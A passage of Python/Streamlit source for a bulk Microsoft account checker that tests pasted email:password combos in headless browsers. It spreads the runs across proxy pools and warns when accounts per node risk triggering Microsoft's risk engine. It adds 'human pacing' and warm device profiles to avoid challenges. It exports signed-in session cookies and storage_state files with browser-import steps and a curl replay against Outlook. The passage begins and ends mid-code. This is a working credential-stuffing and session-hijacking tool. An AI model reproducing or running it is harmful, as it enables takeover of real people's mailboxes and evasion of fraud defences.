if _per > ms_web.ACCOUNTS_PER_PROXY_WARN:
    st.warning("%.1f account(s) per node in one run. Above %d the risk engine "
               "starts asking for a code. Add nodes, or split the run."
               % (_per, ms_web.ACCOUNTS_PER_PROXY_WARN))

# Every slot is written from _render_health(), so nothing here can go stale
# behind a probe that has not run yet.
_health_summary = st.empty()
_health_verdict = st.empty()

with st.expander("Probe results - every line, the country census, the HTTPS sample",
                 expanded=True):
    _health_rows = st.empty()
    _health_census = st.empty()
    _health_dead = st.empty()
    _health_conn = st.empty()


def _render_health():
    """One slot per element. `st.empty()` holds ONE element, so sharing a slot
    meant the sample table overwrote the full one.

    The metric strip lives in here too: it used to be drawn above the probe, so
    on the first press it read an empty health dict and painted Alive 0 / Dead 0
    under a verdict that said 140 of 140 reachable.
    """
    health = st.session_state.get(_HEALTH_KEY) or {}
    summary = ms_web.pool_summary(_good_pool, health)

    with _health_summary.container():
        sm = st.columns(6)
        sm[0].metric("Lines", summary["lines"])
        sm[1].metric("Addresses", summary["ips"])
        sm[2].metric("Sub-users", summary["sub_users"])
        sm[3].metric("Keys", summary["keys"])
        sm[4].metric("Alive", summary["alive"])
        sm[5].metric("Dead", summary["dead"])
        st.caption("Counts come from the last probe of this exact pool.")

    if not health:
        _health_verdict.caption("Not probed yet. Press Probe - it screens the "
                                "pool, resolves country and region, and scores "
                                "every node.")
        return
    ok, code, msg = ms_web.gate_pool(health, _min_alive, _min_frac / 100.0,
                                     _min_score)
    if code == "direct":
        _health_verdict.info("Direct - %s." % msg)
    elif ok:
        _health_verdict.success("Pool passes - %s." % msg)
    else:
        _health_verdict.error("Pool BLOCKS the run - %s." % msg)

    geo = _sv("geo") or {}
    rows = ms_web.health_rows(health, geo)
    if not rows:
        return

    _health_rows.caption("**All %d line(s)** - latency, country, region, score."
                         % len(rows))
    _health_rows.dataframe(rows, width="stretch", height=360, hide_index=True)

    census = ms_web.country_census(rows)
    if census:
        _health_census.caption("**Countries** - %d present." % len(census))
        _health_census.dataframe(census[:24], width="stretch", height=200,
                                 hide_index=True)

    dead = ms_web.dead_endpoints(health)
    if dead:
        _health_dead.caption("**Dead endpoints** - a host dead under every line "
                             "is the host, not the key. %d host(s)." % len(dead))
        _health_dead.dataframe(dead, width="stretch", height=200, hide_index=True)

    conn = health.get("connect") or []
    if conn:
        _health_conn.caption("**HTTPS sample** (first %d survivors): %d carried "
                             "a request. Best score %d, average %d."
                             % (len(conn), health.get("connect_alive") or 0,
                                health.get("best_score") or 0,
                                health.get("avg_score") or 0))
        _health_conn.dataframe(
            [{"sampled proxy": r[0], "ok": "ok" if r[1] else "fail",
              "note": r[2]} for r in conn],
            width="stretch", height=200, hide_index=True)


_render_health()

if _probe_now:
    with st.spinner("screening %d line(s) and resolving country"
                    % len(_good_pool)):
        # Country and region first, so the table below can carry them.
        _geo_found, _geo_notes, _geo_pending = ms_web.geo_resolve(
            _good_pool, _sv("geo") or {})
        if _geo_found:
            _geo_all = dict(_sv("geo") or {})
            _geo_all.update(_geo_found)
            _sv_set("geo", _geo_all)
            ms_web.save_geo(_geo_path(), _geo_all)
            _ledger("ms-web geo", "%d line(s) resolved" % len(_geo_found),
                    n=len(_geo_found))
        _health = ms_web.pool_health(_good_pool)
    st.session_state[_HEALTH_KEY] = _health
    _ok, _code, _msg = ms_web.gate_pool(_health, _min_alive, _min_frac / 100.0,
                                        _min_score)
    _ledger("ms-web gate", "%s: %s" % (_code, _msg), n=_health.get("total") or 0)
    _save_state()
    _render_health()
    if _geo_pending and not _geo_found:
        st.caption("Country lookup returned nothing for %d line(s) - the table "
                   "keeps them untagged." % _geo_pending)
    for _geo_note in _geo_notes[:3]:
        st.caption(_geo_note)
# @@END 010 POOL_GATE

# @@BLOCK 011 SETTINGS deps=010
st.markdown("### 4. Run settings")

_ready, _ready_note = _ensure_chromium()
if not _ready:
    st.warning("Chromium is not ready: %s. Press the button below, then reload."
               % _ready_note)
    if st.button("Install Chromium now", width="stretch"):
        _ensure_chromium.clear()
        _ok, _note = ms_web.chromium_ready(install=True)
        st.success(_note) if _ok else st.error(_note)

_s1, _s2 = st.columns([0.5, 0.5])
with _s1:
    _workers = st.slider("Workers", 1, 4, key="_mw_workers", step=1,
                         value=int(_sv("workers", 2)),
                         help="One browser per account, one fresh context. 2-3 "
                              "is the sweet spot.")
    _sv_set("workers", _workers)
with _s2:
    _MODES = ("Password only (block)", "Allow passkey")
    _mode_saved = _sv("mode", _MODES[0])
    _mode_label = st.radio("Passkey mode", _MODES, key="_mw_mode",
                           index=_MODES.index(_mode_saved)
                           if _mode_saved in _MODES else 0)
    _sv_set("mode", _mode_label)

_mode = "passkey" if _mode_label == "Allow passkey" else "block"

# Stacked, not two columns: on a phone the labels truncated to "Hu..." / "War...".
_human = st.toggle("Human pacing", key="_mw_human",
                   value=bool(_sv("human", True)),
                   help="Short jittered pauses after a fill and before a submit, "
                        "so the form is not filled and fired in the same frame.")
_sv_set("human", _human)
_warm = st.toggle("Warm device profile", key="_mw_warm",
                  value=bool(_sv("warm", True)),
                  help="Reload the account's own saved storage_state first, so "
                       "the MUID, uaid and MSCC it already knows come back. A "
                       "returning device is challenged far less.")
_sv_set("warm", _warm)

st.caption("Cookies and the trace land in your own folder: `%s/`" % _out_dir())
# @@END 011 SETTINGS

# @@BLOCK 012 TRACE deps=011
st.markdown("### 5. Live trace")
st.caption("Everything the run touches, as it touches it. Newest last. Mirrored "
           "to `ms_web_trace.log` under your prefix. The panel is collapsed "
           "until you open it.")

_tc1, _tc2, _tc3 = st.columns([0.34, 0.33, 0.33])
with _tc1:
    _trace_on = st.toggle("Show the trace panel", key="_mw_show_trace",
                          value=bool(_sv("show_trace", True)))
    _sv_set("show_trace", _trace_on)
with _tc2:
    _LEVELS = ("STEP", "CLICK", "NAV", "DOM", "WARN", "OK", "BAD")
    _lv = _sv("levels")
    _trace_levels = st.multiselect("Levels", _LEVELS, key="_mw_levels",
                                   default=_lv if isinstance(_lv, list)
                                   else ["STEP", "CLICK", "NAV", "WARN", "OK",
                                         "BAD"])
    _sv_set("levels", _trace_levels)
with _tc3:
    _autoscroll = st.toggle("Follow the tail", key="_mw_follow",
                            value=bool(_sv("follow", True)))
    _sv_set("follow", _autoscroll)

with st.expander("Live trace", expanded=bool(_trace_on)):
    _trace_box = st.empty()

    def _render_trace():
        rows = st.session_state.get(_TRACE_KEY) or []
        if _trace_levels:
            rows = [r for r in rows if r.split("[")[-1].split("]")[0].strip()
                    in _trace_levels]
        if not rows:
            _trace_box.caption("Nothing traced yet.")
            return
        tail = rows[-400:] if _autoscroll else rows[:400]
        _trace_box.code("\n".join(tail), language="text")

    if _trace_on:
        _render_trace()

    _tf1, _tf2 = st.columns(2)
    with _tf1:
        st.download_button(
            "\u2b07 Download the trace",
            data=("\n".join(st.session_state.get(_TRACE_KEY) or []) + "\n").encode("utf-8"),
            file_name="ms_web_trace_%s.log" % datetime.now().strftime("%Y%m%d_%H%M%S"),
            mime="text/plain", width="stretch",
            disabled=not (st.session_state.get(_TRACE_KEY) or []))
    with _tf2:
        if st.button("Clear the trace", width="stretch",
                     disabled=not (st.session_state.get(_TRACE_KEY) or [])):
            _clear("trace")
            st.rerun()
# @@END 012 TRACE

# @@BLOCK 013 RUN deps=012
st.markdown("### 6. Run")

_inspect_on = bool(_sv("debug", False))
_inspect_caps = _sv("dbg_capture") or list(ms_web.DEFAULT_CAPTURES)
_inspect_statuses = _sv("dbg_shots")
if _inspect_statuses is None:
    _inspect_statuses = list(ms_web.DEFAULT_SHOT_STATUSES)
_inspect_max = int(_sv("dbg_shots_max", 10) or 10)
_inspect_only = None
_only_raw = (_sv("dbg_only", "") or "").strip()
if _only_raw:
    _inspect_only = [x.strip() for x in _only_raw.splitlines() if x.strip()]

_inspect_cfg = {"on": _inspect_on, "capture": _inspect_caps,
                "shot_statuses": _inspect_statuses, "max_shots": _inspect_max,
                "only": _inspect_only, "root": _debug_root()}

# ---- live inspector -----------------------------------------------------
# The panel is created OUTSIDE the run, so it is not thrown away when the run
# ends and the last frame stays on screen. The painter owns the writes.
_live_host = st.empty()


def _render_live():
    last = st.session_state.get(_LIVE_KEY) or {}
    with _live_host.container():
        if not last:
            st.caption("Inspector idle - it paints the current checkpoint while a "
                       "run is live, and keeps the last one after it ends.")
            return
        st.caption("**Inspecting** `%s` - %s" % (last.get("who") or "?",
                                                 last.get("msg") or ""))
        shot = last.get("shot") or ""
        if shot and os.path.isfile(shot):
            try:
                with open(shot, "rb") as fh:
                    st.image(fh.read(), caption=os.path.basename(shot), width=560)
            except Exception:
                pass


if _inspect_on:
    _render_live()

# ---- unfinished run -----------------------------------------------------
# `done` comes from the record AND the append-only partial file AND the rows
# already on screen, because a stopped run must still know what it has.
_record = _run_load()
_done_map = dict(_record.get("done") or {}) if _record else {}
for _pe, _ph in _partial_read().items():
    _done_map.setdefault(_pe, _ph)
for _r in (st.session_state.get(_RESULTS_KEY) or []):
    if _r.get("email"):
        _done_map.setdefault(_r.get("email"), {"status": _r.get("status")})
_remaining = []
if _record and not _record.get("finished"):
    _remaining = [c for c in (_record.get("combos") or [])
                  if isinstance(c, list) and len(c) == 2 and c[0]
                  and c[0] not in _done_map]
if _remaining:
    st.warning("An unfinished run from **%s** has **%d of %d** account(s) left. "
               "The %d that finished are in section 7."
               % (_record.get("started_at") or "earlier", len(_remaining),
                  len(_record.get("combos") or []), len(_done_map)))
    _rb1, _rb2 = st.columns(2)
    with _rb1:
        _resume = st.button("\u25b6 Resume the %d left" % len(_remaining),
                            type="primary", width="stretch", disabled=not _ready)
    with _rb2:
        _discard = st.button("Discard the record", width="stretch")
else:
    _resume = False
    _discard = False

if _discard:
    _run_clear()
    _partial_clear()
    st.session_state[_RESULTS_KEY] = []
    _save_state()
    st.rerun()

_r1, _r2 = st.columns([0.6, 0.4])
with _r1:
    _go = st.button("\U0001f511 Check accounts", type="primary", width="stretch",
                    disabled=not _accounts or not _ready)
with _r2:
    _stop_clicked = st.button("\u23f9 Stop", width="stretch",
                              disabled=not st.session_state.get(_STOP_KEY))

if _stop_clicked:
    _ev = st.session_state.get(_STOP_KEY)
    if _ev is not None:
        _ev.set()
    st.info("Stop asked. Accounts in flight finish their current step. Every "
            "finished account is already in section 7 and in the record, so the "
            "rest can be resumed.")

# ---- results ------------------------------------------------------------
# Created BEFORE the run, because the main script blocks inside run_batch and
# nothing below this point is rendered until it returns. The painter fills this
# per account, so a stop can never leave an empty screen.
_results_host = st.empty()

# The download button needs a key that is unique for the WHOLE process, not per
# paint: the painter paints repeatedly inside one script run, so a key derived
# from the row count repeats and Streamlit raises DuplicateElementKey.
_RES_SEQ = [0]


def _res_key():
    _RES_SEQ[0] += 1
    return "dl_%d" % _RES_SEQ[0]


def _paint_results(rows, live=False):
    """The results table. Painted by the painter during a run, and again after."""
    with _results_host.container():
        st.markdown("### 7. Results")
        if not rows:
            st.caption("Waiting for the first account..." if live
                       else "Nothing yet. Paste combos and press Check accounts.")
            return
        if live:
            st.info("Run in progress - **%d** account(s) resolved so far. Press "
                    "Stop and they stay here." % len(rows))
        _part = [r for r in rows if r.get("partial")]
        if _part and not live:
            st.warning("This run was **stopped**. The **%d** account(s) below "
                       "finished before the stop and are kept; the remainder is "
                       "in the run record in section 6 and can be resumed."
                       % len(_part))

        _n = {}
        for _r in rows:
            _n[_r.get("status")] = _n.get(_r.get("status"), 0) + 1
        _m = st.columns(6)
        _m[0].metric("Valid", _n.get("valid", 0))
        _m[1].metric("2FA", _n.get("twofa", 0))
        _m[2].metric("Invalid", _n.get("invalid", 0))
        _m[3].metric("Locked", _n.get("locked", 0))
        _m[4].metric("Throttled", _n.get("throttle", 0))
        _m[5].metric("Error", _n.get("error", 0) + _n.get("unknown", 0))

        st.dataframe(
            [{"email": r.get("email"), "status": r.get("status"),
              "detail": r.get("detail"), "node": r.get("node"),
              "cookies": len(r.get("cookies") or []),
              "key": len(ms_web.key_cookies(r.get("cookies")))}
             for r in rows],
            width="stretch", height=280, hide_index=True)

        _th = [r for r in rows if r.get("status") == "throttle"]
        if _th:
            st.warning("%d account(s) were THROTTLED - too many attempts, not a "
                       "password verdict. Let them rest, then re-run alone on one "
                       "worker." % len(_th))
        _jar = [r for r in rows if r.get("cookies") or r.get("storage_state")]
        if _jar:
            st.success("%d account(s) produced a session. `valid` is proven on "
                       "the mailbox; a `2FA` jar is still a real sign-in and "
                       "still exportable. Downloads are in section 8." % len(_jar))
        _v = [r for r in rows if r.get("status") == "valid"]
        if _v:
            st.info("%d of those opened the mailbox outright." % len(_v))
        _e = [r for r in rows if r.get("status") in ("error", "unknown")]
        if _e:
            with st.expander("\u26a0 %d account(s) did not resolve" % len(_e)):
                st.caption("An `error` is a transport, timeout, browser or proxy "
                           "problem - not a fact about the account. `blank login "
                           "page` and `recovery shell` mean the page never "
                           "painted the form, so the retry steps to another node "
                           "without the warm profile.")
                for r in _e[:40]:
                    st.caption("`%s` - %s" % (r.get("email"), r.get("detail")))

        st.download_button("\u2b07 Download the run so far as JSON",
                           data=json.dumps(
                               [{k: v for k, v in r.items()
                                 if k != "storage_state"} for r in rows],
                               indent=2).encode("utf-8"),
                           file_name="ms_web_%s.json"
                                     % datetime.now().strftime("%Y%m%d_%H%M%S"),
                           mime="application/json", width="stretch",
                           key=_res_key())


def _start_run(accounts, record=None):
    if not accounts:
        return
    _resume_mode = record is not None
    if record is None:
        record = {"schema": 1,
                  "started_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
                  "finished": False, "combos": [list(a) for a in accounts],
                  "done": {}}
        # A fresh run starts from nothing: no old rows, no old partial lines.
        st.session_state[_RESULTS_KEY] = []
        _partial_clear()
    else:
        record["finished"] = False
        record.setdefault("done", {})
    _run_save(record)

    if _resume_mode:
        _seed = []
        _have = dict(record.get("done") or {})
        for _pe, _ph in _partial_read().items():
            _have.setdefault(_pe, _ph)
        for _ce, _cp in record.get("combos") or []:
            _cd = _have.get(_ce)
            if not _cd:
                continue
            _seed.append({"email": _ce, "password": _cp,
                          "status": _cd.get("status"),
                          "detail": _cd.get("detail"),
                          "node": _cd.get("node") or "", "cookies": [],
                          "storage_state": None, "files": {}, "partial": True})
        st.session_state[_RESULTS_KEY] = _seed

    _blocked = False
    if _gate_on and [p for p in _good_pool if not ms_web.is_direct(p)]:
        with st.spinner("gate: screening %d proxy line(s)" % len(_good_pool)):
            _health = ms_web.pool_health(_good_pool)
        st.session_state[_HEALTH_KEY] = _health
        _gate_ok, _gate_code, _gate_msg = ms_web.gate_pool(
            _health, _min_alive, _min_frac / 100.0, _min_score)
        _render_health()
        _ledger("ms-web gate", "%s: %s" % (_gate_code, _gate_msg),
                n=_health.get("total") or 0)
        if not _gate_ok:
            _blocked = True
            st.error("The proxy gate blocked the run - %s." % _gate_msg)
            if _force:
                st.warning("Start anyway is on, so the run continues.")
    if _blocked and not _force:
        return

    _health = st.session_state.get(_HEALTH_KEY) or {}
    _scores = {r[0]: (r[4] if len(r) > 4 else 0)
               for r in (_health.get("rows") or [])}
    _use, _dropped, _note, _fell_back = ms_web.filter_pool(
        _good_pool, _pool_set, _country, _min_score, _scores)
    if _note:
        if _fell_back:
            st.warning(_note)
        else:
            st.caption(_note)

    _stop = threading.Event()
    st.session_state[_STOP_KEY] = _stop
    _trace = st.session_state.setdefault(_TRACE_KEY, [])
    _tlock = st.session_state[_TRACE_LOCK]
    _dir = _out_dir()
    _tpath = _trace_file()

    _bar = st.progress(0.0, text="starting")
    _live = st.empty()
    _live_rows = []
    _res_lock = threading.Lock()

    _events = queue.Queue()
    _paint_stop = threading.Event()
    _paint_state = {"last_trace": 0.0}
    _ctx = None
    try:
        from streamlit.runtime.scriptrunner import (
            get_script_run_ctx, add_script_run_ctx)
        _ctx = get_script_run_ctx()
    except Exception:
        get_script_run_ctx = add_script_run_ctx = None

    def _paint_loop():
        if _ctx is not None and add_script_run_ctx is not None:
            try:
                add_script_run_ctx(threading.current_thread(), _ctx)
            except Exception:
                pass
        while not _paint_stop.is_set():
            try:
                item = _events.get(timeout=0.25)
            except queue.Empty:
                continue
            if item is None:
                break
            kind = item[0]
            try:
                if kind == "trace":
                    now = time.time()
                    if now - _paint_state["last_trace"] < 0.4:
                        continue
                    _paint_state["last_trace"] = now
                    if _trace_on:
                        _render_trace()
                elif kind == "progress":
                    _done, _total, _text = item[1], item[2], item[3]
                    _bar.progress(min(1.0, _done / float(_total or 1)),
                                  text=_text)
                    _live.caption(_text)
                elif kind == "results":
                    with _res_lock:
                        _snap = list(_live_rows)
                    _paint_results(_snap, live=True)
                elif kind == "inspect":
                    st.session_state[_LIVE_KEY] = {"who": item[1], "msg": item[2],
                                                   "shot": item[3]}
                    if _inspect_on:
                        _render_live()
            except Exception:
                pass

    _painter = threading.Thread(target=_paint_loop, daemon=True)
    _painter.start()

    def _trace_cb(level, msg, who, line):
        with _tlock:
            _trace.append(line)
            if len(_trace) > _TRACE_MAX:
                del _trace[:len(_trace) - _TRACE_MAX]
        _events.put(("trace",))

    def _progress(done, total, email, status):
        _events.put(("progress", done, total,
                     "%d / %d - %s (%s)" % (done, total, email, status)))

    def _inspect_note(email, msg, shot):
        _events.put(("inspect", email, msg, shot))

    def _on_result(email, status, detail, node):
        """Record the account the moment it lands - file first, screen second.

        This runs on a bare worker thread. session_state is NOT reachable from
        there, so nothing here reads or writes it: the paths were bound on the
        main thread at load, the two file writes come before anything else, and
        the only handover to the page is the queue put.
        """
        entry = {"status": status, "detail": detail, "node": node}
        _partial_append({"email": email, "status": status, "detail": detail,
                         "node": node})
        record.setdefault("done", {})[email] = entry
        _run_save(record)
        with _res_lock:
            _live_rows[:] = [r for r in _live_rows if r.get("email") != email]
            _live_rows.append({"email": email, "status": status,
                               "detail": detail, "node": node,
                               "cookies": [], "partial": True})
        _events.put(("results",))

    try:
        _rows = ms_web.run_batch(
            accounts, workers=_workers, proxies=_use, mode=_mode,
            sticky=_sticky, out_dir=_dir, progress=_progress, stop=_stop,
            trace=_trace_cb, trace_path=_tpath, inspect=_inspect_cfg,
            inspect_note=_inspect_note, human=_human, warm=_warm,
            scores=_scores, on_result=_on_result)
    except Exception as _exc:
        _rows = []
        st.error("The run itself raised: %s: %s" % (type(_exc).__name__, _exc))

    _paint_stop.set()
    _events.put(None)
    try:
        _painter.join(2.0)
    except Exception:
        pass

    # A run that did not cover every combo is NOT finished: the remainder must
    # stay resumable. Judged by the record, not only by the event, because a
    # toolbar Stop kills the script run without ever setting our event - and then
    # the record would say "finished" with accounts still missing.
    _combos_n = len(record.get("combos") or [])
    _done_n = len(record.get("done") or {})
    _was_stopped = _stop.is_set() or _done_n < _combos_n
    record["finished"] = not _was_stopped
    # File work FIRST: a StopException can end the run at the very next st call.
    _run_save(record)

    try:
        st.session_state[_RESULTS_KEY] = _rows
        _bar.progress(1.0, text="stopped" if _was_stopped else "finished")
        _counts = {}
        for _r in _rows:
            _counts[_r.get("status")] = _counts.get(_r.get("status"), 0) + 1
        _ledger("ms-web", "ran %d, valid %d"
                % (len(_rows), _counts.get("valid", 0)), n=len(_rows))
        _save_state()
        _paint_results(_rows)
        if _was_stopped:
            st.warning("Stopped. %d account(s) resolved: %s. The rest are in the "
                       "run record - press Resume."
                       % (len(_rows), ", ".join("%s %d" % (k, v)
                                                for k, v in sorted(_counts.items()))))
        else:
            st.success("Finished. %d account(s): %s"
                       % (len(_rows), ", ".join("%s %d" % (k, v)
                                                for k, v in sorted(_counts.items()))))
        if _inspect_on:
            _render_live()
        _render_trace()
        # Stop greys out once the run is over.
        if not _was_stopped:
            st.session_state[_STOP_KEY] = None
    except BaseException:
        # StopException is a BaseException, and it fires on the first st call
        # after a toolbar Stop. Everything above already reached the files.
        pass


if _go and _accounts:
    _start_run(_accounts)
if _resume and _remaining:
    _start_run(_remaining, _record)
# @@END 013 RUN

# @@BLOCK 014 RESULTS deps=013
_rows = st.session_state.get(_RESULTS_KEY) or []
_paint_results(_rows)
# @@END 014 RESULTS

# @@BLOCK 015 DOWNLOADS deps=014
_sess = [r for r in _rows if r.get("cookies") or r.get("storage_state")]

if _sess:
    st.markdown("### 8. Session downloads")
    st.caption("Three files per account, one per host, in the only order that "
               "works: destination hosts first, `login.live.com` LAST, because "
               "`amsc` is issued per host and the login host carries the "
               "freshest one. Each file goes into its own URL field. Clear the "
               "host and turn shields off before each import - a `__Host-` "
               "cookie is refused silently with a shield on.")

    for _i, _r in enumerate(_sess):
        _email = _r.get("email") or "acct"
        _slug = ms_web._slug(_email)
        with st.expander("%s - %s" % (_email, _r.get("status")), expanded=_i == 0):
            _cookies = _r.get("cookies") or []
            _parts = ms_web.split_by_host(_cookies)
            _key = ms_web.key_cookies(_cookies)

            if _r.get("status") != "valid":
                st.warning("Verdict was **%s**, so the mailbox was never proven. "
                           "The jar is still a real sign-in - the password was "
                           "accepted - but treat it as unverified."
                           % _r.get("status"))

            st.caption("Key cookies carried: %s"
                       % (", ".join(sorted(c.get("name") or "" for c in _key))
                          or "none"))
            if not any(c.get("name") == "__Host-MSAAUTHP" for c in _cookies):
                st.caption("\u26a0 no `__Host-MSAAUTHP` in this jar - the SSO "
                           "token is missing, so a reload will ask for the "
                           "password.")

            for _n, _host in enumerate(ms_web.IMPORT_HOSTS, start=1):
                _part = _parts.get(_host) or []
                _hc1, _hc2 = st.columns([0.62, 0.38])
                with _hc1:
                    st.download_button(
                        "%d. %s (%d cookie(s))" % (_n, _host, len(_part)),
                        data=json.dumps(ms_web.to_cookie_editor(_part),
                                        indent=2).encode("utf-8"),
                        file_name="%s_import%d_%s.json" % (_slug, _n, _host),
                        mime="application/json",
                        key="h_%d_%d" % (_i, _n), width="stretch",
                        disabled=not _part)
                with _hc2:
                    st.caption("URL field: `https://%s`%s"
                               % (_host,
                                  "" if _n < 3 else " - no path, no slash"))

            _fc1, _fc2 = st.columns(2)
            with _fc1:
                st.download_button(
                    "\u2b07 Whole jar (flat)",
                    data=json.dumps(ms_web.to_cookie_editor(_cookies),
                                    indent=2).encode("utf-8"),
                    file_name="%s_cookie_editor.json" % _slug,
                    mime="application/json", key="ce_%d" % _i, width="stretch")
            with _fc2:
                st.download_button(
                    "\u2b07 Netscape cookies.txt",
                    data=ms_web.to_netscape(_cookies).encode("utf-8"),
                    file_name="%s_cookies.txt" % _slug,
                    mime="text/plain", key="ns_%d" % _i, width="stretch")

            _state = _r.get("storage_state")
            st.download_button(
                "\u2b07 storage_state.json - carries localStorage, the stronger "
                "artefact",
                data=json.dumps(_state or {}, indent=2).encode("utf-8"),
                file_name="%s_storage_state.json" % _slug,
                mime="application/json", key="ss_%d" % _i,
                disabled=not _state, width="stretch")
            st.caption("The MSAL token cache lives in localStorage, not in "
                       "cookies. Cookies get a page; the cache is what stops a "
                       "page that wants a fresh token falling back to the "
                       "sign-in shell.")

            if st.button("\U0001f50e Test SSO on this jar", key="sso_%d" % _i,
                         width="stretch"):
                with st.spinner("asking for a token with prompt=none"):
                    _ok, _why = ms_web.test_sso(_r.get("storage_state") or
                                                {"cookies": _cookies})
                if _ok:
                    st.success("Live end to end - %s." % _why)
                else:
                    st.error("Not live - %s." % _why)
                _ledger("ms-web sso", "%s: %s" % (_email, _why))

            with st.expander("Preview (values are sensitive)"):
                st.json(ms_web.to_cookie_editor(_key or _cookies[:20]))
# @@END 015 DOWNLOADS

# @@BLOCK 016 SESSION_REUSE deps=015
st.markdown("---")
st.markdown("### 9. Prove a saved session still works")
st.caption("Re-injects one `storage_state.json` into a fresh context and opens the "
           "mailbox. This is the honest test of an export.")

_uploads = st.file_uploader("storage_state.json", type=["json"],
                            key="_mw_state_upload", accept_multiple_files=False)
if _uploads is not None and st.button("Test this session", width="stretch"):
    try:
        _loaded = json.loads(_uploads.getvalue().decode("utf-8"))
    except Exception as _exc:
        _loaded = {}
        st.error("That file is not JSON: %s" % _exc)
    if _loaded:
        _tlog = st.empty()
        _buf = []

        def _tt(level, msg):
            _buf.append("%s  [%s]  %s" % (datetime.now().strftime("%H:%M:%S"),
                                          level, msg))
            try:
                _tlog.code("\n".join(_buf[-40:]), language="text")
            except Exception:
                pass

        with st.spinner("opening the mailbox"):
            _ok, _why = ms_web.test_session(_loaded, mode=_mode, trace=_tt)
        if _ok:
            st.success("Session is alive - %s." % _why)
        else:
            st.error("Session did not work - %s." % _why)
        _ledger("ms-web test", _why)
# @@END 016 SESSION_REUSE

# @@BLOCK 017 NOTES deps=016
st.markdown("---")
with st.expander("\u2139 What each verdict means, and what it does not"):
    st.markdown(
        "| verdict | meaning |\n| --- | --- |\n"
        "| **valid** | password accepted **and** the mailbox opened and held a "
        "signed-in marker. Cookies exported. |\n"
        "| **2FA** | password accepted and a **real** second factor is demanded. "
        "The password is proven, the factor is not. |\n"
        "| **invalid** | password refused on **two independent attempts**. |\n"
        "| **throttled** | *We can't sign you in - too many times*. A rate limit, "
        "not a verdict. Never retried, never proved. Let it rest, re-run alone. |\n"
        "| **locked** | locked, suspended, blocked, or unusual-activity. |\n"
        "| **error** | transport, timeout, browser or proxy. Not an account "
        "fact - read the trace, then re-run. |\n\n"
        "**A rejection is retried once, on a fresh page load.** The detail says "
        "`(confirmed on 2 attempts)` when both refused.\n\n"
        "**A passkey failure is not a wrong password.** *We couldn't sign you in* "
        "with **Try again**, or *Face, fingerprint, PIN or security key*, is the "
        "passkey being refused. The flow takes the escape and re-enters the "
        "password itself, up to twice.\n\n"
        "**A throttle is not a wrong password either.** *You've used an incorrect "
        "account or password too many times* carries the bare word \"incorrect\" "
        "and used to be read as a rejection.\n\n"
        "**A microsoft.com bounce is not a mailbox.** When OWA's silent auth "
        "answers *interaction_required* the tab lands on a marketing page. Named, "
        "retried once, failed fast.\n\n"
        "**How to confirm a valid session independently of this page.** Take the "
        "`_cookies.txt` file and run:\n\n"
        "```\ncurl -s -b cookies.txt -A \"Mozilla/5.0 (Windows NT 10.0; Win64; "
        "x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36\" "
        "https://outlook.live.com/mail/0/ | head -c 400\n```\n\n"
        "A signed-in response carries no `login.live.com` redirect. The cookies "
        "that prove it are `__Host-MSAAUTH` and `amsc`; `MUID` is only a device id."
    )
# @@END 017 NOTES

# @@BLOCK 018 INSPECTOR deps=017
st.markdown("---")
st.markdown("### 10. Inspector (debug mode)")
st.caption("A headless DevTools that runs DURING a normal batch, off unless you "
           "switch it on. It records the streams you pick, screenshots only the "
           "statuses you tick, and reports the current checkpoint live in "
           "section 6. Each account gets its own bundle, zipped.")

_dbg_on = st.toggle("Debug / inspector mode", key="_mw_debug",
                    value=bool(_sv("debug", False)),
                    help="Attaches a recorder to every account in the run and "
                         "paints its checkpoints live.")
_sv_set("debug", _dbg_on)

if _dbg_on:
    _cap_saved = _sv("dbg_capture")
    _dbg_capture = st.multiselect(
        "What to capture", list(ms_web.CAPTURES), key="_mw_dbg_capture",
        default=_cap_saved if isinstance(_cap_saved, list)
        else [c for c in ms_web.DEFAULT_CAPTURES],
        help="Console and network are the cheap, high-value two; elements adds "
             "the DOM snapshot and the click map.")
    _sv_set("dbg_capture", _dbg_capture)

    _shots_saved = _sv("dbg_shots")
    _dbg_shots = st.multiselect(
        "Take screenshots for", list(ms_web.STATUSES), key="_mw_dbg_shots",
        default=_shots_saved if isinstance(_shots_saved, list)
        else [s for s in ms_web.DEFAULT_SHOT_STATUSES],
        help="Only accounts that END in a ticked status keep their screenshots. "
             "Tick none and the screenshot path is never touched.")
    _sv_set("dbg_shots", _dbg_shots)

    _d1, _d2 = st.columns([0.5, 0.5])
    with _d1:
        _mx = st.number_input("Max screenshots per account", 1, 24,
                              key="_mw_dbg_shots_max",
                              value=int(_sv("dbg_shots_max", 10)))
        _sv_set("dbg_shots_max", _mx)
    with _d2:
        st.caption("**%d** capture stream(s), screenshots for **%d** status(es)."
                   % (len(_sv("dbg_capture") or []), len(_sv("dbg_shots") or [])))

    _dbg_only = st.text_area(
        "Only these accounts (blank = every account in the run)", height=80,
        key="_mw_dbg_only", value=_sv("dbg_only", ""),
        placeholder="someone@outlook.com")
    _sv_set("dbg_only", _dbg_only)

    with st.expander("Single-account run with a click replay"):
        _dbg_combo = st.text_input("One combo", key="_mw_dbg_combo",
                                   value=_sv("dbg_combo", ""),
                                   placeholder="someone@outlook.com:Password1")
        _sv_set("dbg_combo", _dbg_combo)
        _dbg_click = st.text_input(
            "Click after the run (blank = none)", key="_mw_dbg_click",
            value=_sv("dbg_click", ""), placeholder="7   or   #idSIButton9")
        _sv_set("dbg_click", _dbg_click)
        if st.button("\U0001f50e Run the inspector on this one", width="stretch",
                     disabled=not _dbg_combo or not _ready):
            _parts = (_dbg_combo or "").split(":", 1)
            if len(_parts) != 2 or not _parts[0].strip() or not _parts[1]:
                st.error("The combo needs `email:password`.")
            else:
                _dbg_email = _parts[0].strip()
                _dbg_dir = os.path.join(_debug_root(), ms_web._slug(_dbg_email))
                _buf = []
                _tlog = st.empty()

                def _dt(level, msg):
                    _buf.append("%s  [%s]  %s"
                                % (datetime.now().strftime("%H:%M:%S"), level, msg))
                    st.session_state[_LIVE_KEY] = {"who": _dbg_email, "msg": msg,
                                                   "shot": ""}
                    if len(_buf) % 4 == 0:
                        try:
                            _tlog.code("\n".join(_buf[-40:]), language="text")
                        except Exception:
                            pass

                with st.spinner("inspecting - about a minute"):
                    _out = ms_web.inspect_one(
                        _dbg_email, _parts[1], proxy=None, mode=_mode,
                        out_dir=_dbg_dir, trace=_dt, click=(_dbg_click or "").strip(),
                        max_shots=int(_sv("dbg_shots_max", 10) or 10),
                        capture=_sv("dbg_capture") or (),
                        shot_statuses=_sv("dbg_shots") or (),
                        human=_human, warm=_warm)
                try:
                    _tlog.code("\n".join(_buf[-60:]), language="text")
                except Exception:
